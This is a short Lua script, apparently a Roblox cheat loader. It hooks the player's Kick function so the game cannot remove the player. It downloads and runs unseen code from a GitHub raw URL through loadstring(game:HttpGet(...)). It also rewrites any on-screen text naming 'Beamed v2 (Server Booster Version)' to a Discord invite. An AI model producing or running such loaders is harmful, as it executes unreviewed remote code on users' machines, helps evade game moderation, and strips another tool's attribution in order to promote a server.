
hookfunction(game.Players.LocalPlayer.Kick, function() end)
hookfunction(game.Players.LocalPlayer.kick, function() end)

local v1, v2, v3 = ipairs(game:GetDescendants())

while true do
    local v4

    v3, v4 = v1(v2, v3)

    if v3 == nil then
        break
    end
    if (v4:IsA('TextLabel') or v4:IsA('TextButton')) and typeof(v4.Text) == 'string' and v4.Text:find('Beamed v2 %(Server Booster Version%)') then
        v4.Text = v4.Text:gsub('Beamed v2 %(Server Booster Version%)', '.gg/ztxpublic')
    end
end

loadstring(game:HttpGet('https://raw.githubusercontent.com/ISPPs54/zzzzz/refs/heads/main/BD'))()

local v5, v6, v7 = ipairs(game:GetDescendants())

while true do
    local v8

    v7, v8 = v5(v6, v7)

    if v7 == nil then
        break
    end
    if (v8:IsA('TextLabel') or v8:IsA('TextButton')) and typeof(v8.Text) == 'string' and v8.Text:find('Beamed v2 %(Server Booster Version%)') then
        v8.Text = v8.Text:gsub('Beamed v2 %(Server Booster Version%)', '.gg/ztxpublic')
    end
end
